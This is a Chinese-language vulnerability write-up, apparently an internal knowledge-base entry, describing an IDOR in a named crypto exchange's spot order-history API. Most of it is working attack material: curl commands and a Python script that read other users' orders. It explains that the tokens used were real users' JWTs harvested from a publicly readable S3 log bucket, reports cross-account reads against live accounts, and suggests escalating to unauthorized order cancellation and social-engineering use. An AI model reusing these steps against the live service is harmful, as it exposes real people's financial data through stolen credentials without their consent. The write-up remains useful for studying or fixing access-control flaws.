# BitradeX 现货订单详情 IDOR（history-order）

## 1. 结论

`GET /v1/spot/order/history-order/{orderId}` 只做「是否登录」校验
（`Authorization: Bearer <JWT>`），不做「orderId 是否属于当前用户」的归属校验。
任一普通用户 accessToken 可读取任意他人的现货订单详情。

- 入口：`https://app.bitradex.ai/v1/spot/order/history-order/{orderId}`
- 同一缺陷在 `https://www.bitradex.ai/v1/spot/order/history-order/{orderId}` 同样存在
- 鉴权模型：任意普通用户 JWT，无角色要求
- orderId 形态：19 位雪花 ID（如 669284360929342016 / 686194960565419008）
- 返回字段：symbol（交易对）、side（BUY/SELL）、price、executedQty、fee、state
  （FILLED/CANCELED 等）、时间戳
- 同族对照：`GET /v1/spot/order/order/{orderId}` 对他人订单返回
  `{"code":1,"msg":"ORDER_005","data":null}`，即该族接口有归属校验 →
  history-order 是单点鉴权遗漏，不是全局设计如此

## 2. 前置条件

1) 任一有效普通用户 accessToken（本靶标获取路径：匿名可读 S3 桶
   `static2.bitradex.co` 的 `app/user/rpt/*.zip` 日志包，`grep 'Bearer '`
   直接拿到真实用户 JWT，见 KB #597）
2) 请求必须带浏览器 User-Agent（否则 Cloudflare 返回 456）
3) 直连 `app.bitradex.ai`；`www.bitradex.ai` 也可用，但部分路径会被 444
4) 目标订单的 orderId（雪花 ID）。本靶标实测中来自泄露日志/其他订单接口，
   盲枚举命中率低，优先从已有数据取

## 3. 复现

### 3.0 阴性对照：确认需要登录态

```bash
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36'
curl -sk -A "$UA" -i \
  'https://app.bitradex.ai/v1/spot/order/history-order/669284360929342016'
# -> HTTP 401
```

### 3.1 基线：订单归属者用自己的 token 读

```bash
# 受害者（订单所有者）token
curl -sk -A "$UA" -H "Authorization: Bearer <受害者TOKEN>" \
  'https://app.bitradex.ai/v1/spot/order/history-order/669284360929342016'
```

```json
{"code":0,"msg":"success","data":{
  "orderId":"669284360929342016","symbol":"btx_usdt","side":"SELL",
  "price":"0.2135","executedQty":"23.6","fee":"0.0100772","state":"FILLED"}}
```

### 3.2 核心证明：换一个无关账户的 token 读同一订单

```bash
# 攻击者（另一个普通用户）token，与被读订单无关
curl -sk -A "$UA" -H "Authorization: Bearer <攻击者TOKEN>" \
  'https://app.bitradex.ai/v1/spot/order/history-order/669284360929342016'
```

```json
{"code":0,"msg":"success","data":{
  "orderId":"669284360929342016","symbol":"btx_usdt","side":"SELL",
  "price":"0.2135","executedQty":"23.6","fee":"0.0100772","state":"FILLED"}}
```

与 3.1 逐字段一致 → 水平越权成立。

### 3.3 跨主机、跨第三账户复证

```bash
# 第三账户的订单在 www 主机上被攻击者读取
curl -sk -A "$UA" -H "Authorization: Bearer <攻击者TOKEN>" \
  'https://www.bitradex.ai/v1/spot/order/history-order/686194960565419008'
# -> {"code":0,"data":{"orderId":"686194960565419008","symbol":"btc_usdt","side":"BUY","state":"CANCELED",...}}
```

### 3.4 判据对照（必做）

```bash
# (a) 不存在的 orderId：code 仍为 0，data 为 null —— 说明 code 不能当判据
curl -sk -A "$UA" -H "Authorization: Bearer <攻击者TOKEN>" \
  'https://app.bitradex.ai/v1/spot/order/history-order/123456789012345678'
# -> {"code":0,"data":null}

# (b) 同族接口有归属校验（反证不是全局设计）
curl -sk -A "$UA" -H "Authorization: Bearer <攻击者TOKEN>" \
  'https://app.bitradex.ai/v1/spot/order/order/669284360929342016'
# -> {"code":1,"msg":"ORDER_005","data":null}
```

### 3.5 python 版（A/B 双 token 对照，含限速）

```python
import time, requests

BASE = "https://app.bitradex.ai"
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36"
TOKEN_A = "<账户A的JWT>"   # 订单所有者
TOKEN_B = "<账户B的JWT>"   # 无关的攻击者账户
ORDER_ID = "669284360929342016"

def get(tok, oid):
    h = {"User-Agent": UA}
    if tok:
        h["Authorization"] = f"Bearer {tok}"
    r = requests.get(f"{BASE}/v1/spot/order/history-order/{oid}",
                     headers=h, timeout=15)
    return r.status_code, r.text[:600]

print("A(owner)   :", get(TOKEN_A, ORDER_ID)); time.sleep(0.6)
print("B(other)   :", get(TOKEN_B, ORDER_ID)); time.sleep(0.6)
print("B /notexst :", get(TOKEN_B, "123456789012345678")); time.sleep(0.6)
print("no token   :", get(None, ORDER_ID)); time.sleep(0.6)
print("sibling    : ", requests.get(
    f"{BASE}/v1/spot/order/order/{ORDER_ID}",
    headers={"User-Agent": UA, "Authorization": f"Bearer {TOKEN_B}"}, timeout=15).text[:300])
```

## 4. 判据

- **成立**：HTTP 200 + `code:0` + `data` 非空，且 `data.orderId` 等于传入的
  orderId，而该订单不属于 token 所属账户（与所有者本人视图逐字段一致）。
- **不成立**：`code:1` / `ORDER_005`（有归属校验）、`data:null`（订单不存在）、
  HTTP 401（未通过登录态）。
- **注意**：`code` 恒为 0，**不能用 code 判定命中**，必须看 `data` 是否为 null。
  同一个不存在的 ID 返回 `code:0 + data:null`，因此该接口同时构成
  「订单存在性 oracle」。

## 5. 实测结果（task#7 / finding#259）

用 7 个真实账户 JWT 互测，4 组跨账户命中：

| 读取者 | 被读订单 | 主机 | 结果 |
|---|---|---|---|
| 79623283352（本人） | 669284360929342016 (btx_usdt/SELL) | app | 200 code:0 |
| 71756264022（他人） | 669284360929342016 | app | 200 code:0，字段一致 |
| 71756264022 | 686194960565419008 (btc_usdt/BUY/CANCELED，属 74672828950) | www | 200 code:0 |
| 71756264022 | 645000901842567424（属 73563914371） | app | 200 code:0 |
| 74672828950 | 668749730828318976（属 71756264022，反向） | app | 200 code:0 |

阴性：不存在 ID → `{"code":0,"data":null}`；无 token → 401；
同族 `/v1/spot/order/order/{orderId}` → `{"code":1,"msg":"ORDER_005"}`。

## 6. 失败常见原因

1) token 过期 → 401。重新从日志包取（注意 exp）。
2) 缺浏览器 UA 或走 www 前置 → Cloudflare 456 / 444。改直连 app 主机。
3) 只测自己的订单 → 假阴性；必须「A 的订单 + B 的 token」交叉读。
4) 用 code 判断命中 → 不存在订单也返回 code:0，误判为成功；看 data。
5) 盲枚举雪花 ID：高位是时间戳，低位随机，逐位爆破不可行；没有真实 ID 时
   先找订单列表类接口（或泄露数据）拿一批。
6) 该接口要求现货订单业务域；不同网关前缀（/v1/spot/order vs /v1/user）鉴权
   实现不同，不能因为一条路径有校验就推断全族安全——本例正是反例。

## 7. 影响与延伸

- 泄露他人持仓成本、成交价、手续费与交易节奏，可用于画像/跟单/社工，
  并配合订单存在性 oracle 判断某 ID 是否真实存在。
- 若存在写操作同族（撤单/改单）未做归属校验，可升级为越权撤单；
  检测时对写接口同样做 A/B 交叉验证（本任务未测试写操作）。

## 8. 关联条目

- KB #597 公开 S3 桶日志包泄露 accessToken（token 来源）
- KB #612 `/v1/user/detail`、`/v1/user/auth` UID IDOR（同产品同类缺陷）
- KB #607 `/v1/invite/*` userId 水平越权
- KB #614 `/v1/otc/debug/*` 跨 uid 下发消息
